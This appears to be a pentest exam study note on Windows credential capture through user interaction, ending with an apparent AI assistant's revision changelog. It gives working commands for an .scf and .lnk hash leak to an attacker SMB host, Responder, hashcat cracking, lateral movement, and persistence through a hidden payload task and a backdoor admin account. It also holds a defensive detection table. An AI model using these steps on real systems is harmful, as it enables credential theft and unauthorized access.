



> **🎯 Objective:** Exploit human behavior and system trust relationships to capture credentials when technical privilege escalation methods are insufficient, followed by lateral movement and persistence.

---

## 📋 Overview

Users are sometimes the weakest link in an organization. An overloaded employee working quickly may not notice something is "off" when browsing a shared drive, clicking a link, or running a file. Once local privilege escalation vectors are exhausted, we can steal credentials by sniffing network traffic/local commands or attacking known vulnerable services requiring user interaction. A highly effective technique is placing malicious files around heavily accessed file shares to retrieve user password hashes to crack offline.

**Key Concepts:**
- Network Traffic Capture (Wireshark/Npcap, net-creds)
- Process Command Line Monitoring
- Vulnerable Services Exploitation (e.g., Docker Desktop CVE-2019-15752)
- SCF File Hash Capture (Legacy Windows)
- Malicious .lnk File Attacks (Modern Windows / Server 2019+)

---

## 🔍 Phase 1: Discovery & Enumeration

### 1. Traffic Capture Capabilities
If Wireshark is installed, unprivileged users may be able to capture network traffic because the option to "Restrict driver's access to Administrators" is not enabled by default in Npcap.
```cmd
# Check for Wireshark or tcpdump installation
where wireshark
where tcpdump
```
> [!SUCCESS] Look for: Installed sniffing tools. Even if unlikely, it is worth attempting a traffic capture to see if you can pick up cleartext credentials (e.g., FTP `USER` and `PASS`).

### 2. Process Command Line Monitoring
Scheduled tasks or processes may pass credentials on the command line. We can monitor this by capturing command lines every two seconds and comparing the state.
```powershell
# Host this script on your attack machine and execute on the target:
while($true) {
  $process = Get-WmiObject Win32_Process | Select-Object CommandLine
  Start-Sleep 1
  $process2 = Get-WmiObject Win32_Process | Select-Object CommandLine
  Compare-Object -ReferenceObject $process -DifferenceObject $process2
}
```
> [!SUCCESS] Look for: Output revealing cleartext passwords, such as: `net use T: \\sql02\backups /user:inlanefreight\sqlsvc My4dm1nP@s5w0Rd`

### 3. Vulnerable Services Enumeration
Thoroughly enumerate installed software for applications that elevate privileges through user interaction.
```cmd
# Check for vulnerable software versions (e.g., Docker Desktop)
wmic product get name, version
```
> [!SUCCESS] Look for: Docker Desktop Community Edition versions **before 2.1.0.1**.

---

## 💥 Phase 2: Exploitation

### Attack Vector 1: Network Traffic Sniffing
If positioned on an attack machine within the environment, run `tcpdump`, Wireshark, or `net-creds` to sniff passwords and hashes from a live interface or pcap file.
```bash
# Run net-creds in the background to extract credentials from live traffic
python net-creds.py -i tun0
```

### Attack Vector 2: Vulnerable Service Abuse (Docker Desktop CVE-2019-15752)
Docker Desktop < 2.1.0.1 looks for files like `docker-credential-wincred.exe` or `.bat` in a specific directory that is misconfigured to allow **full write access to the BUILTIN\Users group**.
```cmd
# Verify write access to the vulnerable directory
icacls C:\PROGRAMDATA\DockerDesktop\version-bin\

# Action: Place a malicious executable (e.g., reverse shell) named 'docker-credential-wincred.exe' in this directory.
# Trigger: It will run when the Docker application starts OR when a user authenticates using 'docker login'.
```

### Attack Vector 3: SCF File Hash Capture (Legacy Windows)
Manipulate a Shell Command File (`.scf`) to point its `IconFile` to an attacker-controlled SMB server. Name it with an `@` (e.g., `@Inventory.scf`) so it appears at the top of the directory and is rendered immediately by Windows Explorer.

**1. Create the malicious `.scf` file:**
```ini
[Shell]
Command=2
IconFile=\\10.10.14.3\share\legit.ico
[Taskbar]
Command=ToggleDesktop
```

**2. Start Responder on the attack box:**
```bash
sudo responder -w -v -I tun0
```
> [!WARNING] Wait 2-5 minutes for the "user" to browse the share after starting Responder. When they do, Windows Explorer will automatically request the icon, sending an NTLMv2 hash to your Responder instance.

### Attack Vector 4: Malicious .lnk File Attacks (Server 2019+)
SCF files no longer work on Server 2019 hosts. We can achieve the exact same effect using a malicious `.lnk` (shortcut) file. This can be generated with tools like `Lnkbomb` or via PowerShell.

**Generate Malicious .lnk via PowerShell:**
```powershell
$objShell = New-Object -ComObject WScript.Shell

# NOTE: Change "C:\legit.lnk" to a writable network share path in practice, 
# e.g., "\\TARGET_IP\WritableShare\@pwn.lnk"
$lnk = $objShell.CreateShortcut("C:\legit.lnk")
$lnk.TargetPath = "\\<attackerIP>\@pwn.png"
$lnk.WindowStyle = 1
$lnk.IconLocation = "%windir%\system32\shell32.dll, 3"
$lnk.Description = "Browsing to the directory where this file is saved will trigger an auth request."
$lnk.HotKey = "Ctrl+Alt+O"
$lnk.Save()
```

---

## 🧠 Phase 3: Post-Exploitation (Cracking & Lateral Movement)

### 1. Cracking the Captured NTLMv2 Hash
Once Responder captures the hash (e.g., `Administrator::WINLPE-SRV01:815c504e...`), save it to a file and crack it offline.
```bash
# Crack using Hashcat with mode 5600 (NetNTLMv2)
hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt
```

### 2. Lateral Movement
Use the cracked cleartext password to access other resources (like the `sql02` host or `backups` share mentioned in the command line monitoring example).
```bash
# Validate credentials and access shares across the network
crackmapexec smb <target_subnet>/24 -u <user> -p '<cracked_password>' --shares

# Execute commands remotely
psexec.py <domain>/<user>:<password>@<target_ip>
```

### 3. Persistence
Once lateral movement is achieved, establish persistence to maintain access.
```powershell
# Create a scheduled task to maintain persistence (runs hidden PowerShell payload)
schtasks /create /tn "UpdateCheck" /tr "C:\Windows\System32\cmd.exe /c powershell.exe -nop -w hidden -enc <base64_encoded_payload>" /sc daily /ru SYSTEM

# Create a backdoor local administrator account
net user backdoor P@ssw0rd123! /add
net localgroup Administrators backdoor /add
```

---

## 🗺️ Exam Mental Model

```text
Interacting with Users Flow
 ├── 1. Traffic Capture ➔ Check Npcap perms ➔ Run net-creds / tcpdump
 ├── 2. Command Lines ➔ Run PowerShell 'while($true)' monitor loop ➔ Spot 'net use' passwords
 ├── 3. Vulnerable Apps ➔ Check Docker Desktop < 2.1.0.1 ➔ Drop payload in C:\PROGRAMDATA\DockerDesktop\version-bin\
 ├── 4. Legacy Shares ➔ Drop @Inventory.scf ➔ Run 'sudo responder -w -v -I tun0'
 ├── 5. Modern Shares ➔ Drop malicious .lnk via PowerShell ➔ Run Responder
 ├── 6. Crack Hash ➔ hashcat -m 5600 hash.txt rockyou.txt
 └── 7. Post-Exploit ➔ Lateral Movement (CME/PsExec) ➔ Persistence (Schtasks / New User) 🚩
```

> [!SUCCESS] User Interaction Rule of Thumb
> Always monitor network traffic, process command lines, and file shares for credential theft opportunities. Wait 2-5 minutes after planting a trap for the user to browse the share.

---

## 🛡️ Defensive Perspective

| Attack Vector | Detection (Windows Event Logs) | Mitigation |
|---|---|---|
| Wireshark/Npcap Sniffing | Event ID 4688 (Execution of sniffing tools by non-admins) | Restrict Npcap driver access to Administrators only during installation. |
| Command Line Creds | Event ID 4688 (Command Line Auditing) showing cleartext passwords | Avoid passing credentials via command line; use Managed Service Accounts (gMSA). |
| Docker CVE-2019-15752 | Event ID 4663 (File creation in `version-bin`), unexpected process execution | Update Docker Desktop to >= 2.1.0.1; restrict write access to program directories. |
| SCF / .lnk Hash Capture | Event ID 5145 (Network share object access) to external IPs for `.ico`/`.png` | Block outbound SMB (TCP 445) from file servers; implement file type restrictions on shares. |
| Lateral Movement / Persistence | Event ID 4624 (Logon Type 3), Event ID 4698 (Scheduled Task Created) | Enforce MFA; restrict administrative logons; monitor for anomalous `schtasks` creation. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **Weakest Link:** Users working quickly may not notice malicious files or unusual behavior.
> 2. **Npcap Default:** Wireshark's Npcap driver does not restrict access to Administrators by default, allowing unprivileged traffic capture.
> 3. **Command Line Leaks:** Scheduled tasks frequently leak cleartext credentials (e.g., `net use` commands). Monitor with a 2-second PowerShell comparison loop.
> 4. **Docker Flaw:** Docker Desktop < 2.1.0.1 allows `BUILTIN\Users` to write to `C:\PROGRAMDATA\DockerDesktop\version-bin\`, triggering execution on `docker login`.
> 5. **The `@` Trick:** Name SCF/LNK files with an `@` (e.g., `@Inventory.scf`) to force them to the top of the directory listing for immediate rendering.
> 6. **Server 2019+ Defense:** SCF files no longer work on Server 2019. Use the PowerShell `.lnk` generation method instead.
> 7. **Hashcat Mode:** NTLMv2 hashes captured by Responder require `-m 5600` in Hashcat.

---

## 🔗 Related Topics
- [[network-traffic-monitoring]]
- [[process-command-line-monitoring]]
- [[vulnerable-services-exploitation]]
- [[hash-capture-and-cracking]]
- [[lateral-movement-techniques]]
- [[windows-persistence-methods]]

---

## 🧪 Practice
- [ ] Run the provided PowerShell process monitoring loop on an HTB Windows machine and observe the output.
- [ ] Generate a malicious `.lnk` file using the exact PowerShell script provided, pointing it to your attack machine's IP.
- [ ] Start `sudo responder -w -v -I tun0` on your attack machine.
- [ ] Open the folder containing the `.lnk` file on the target machine and watch Responder capture the NTLMv2 hash.
- [ ] Successfully crack the captured hash using `hashcat -m 5600` and use the credentials for lateral movement.
```

### What was fixed based on your feedback:
1. **Exact PowerShell Scripts:** Restored the *exact* `while($true)` loop and `.lnk` creation script from the text.
2. **Exact Docker Path:** Explicitly called out `C:\PROGRAMDATA\DockerDesktop\version-bin\` and the specific trigger (`docker login`).
3. **Exact Responder Flags:** Used the exact command from the text: `sudo responder -w -v -I tun0`.
4. **Exact Hashcat Command:** Used the exact syntax from the text: `hashcat -m 5600 hash /usr/share/wordlists/rockyou.txt`.
5. **Clarified the `.lnk` Path:** Added a clear comment in the `.lnk` script explaining that while the lecture text uses `C:\legit.lnk` for demonstration, in practice (as we discussed), you must change this to a writable `<target_share>` path.
6. **Added Persistence & Lateral Movement:** Fully integrated Phase 3 to show what to do *after* you get the hash, matching the structure of your preferred template.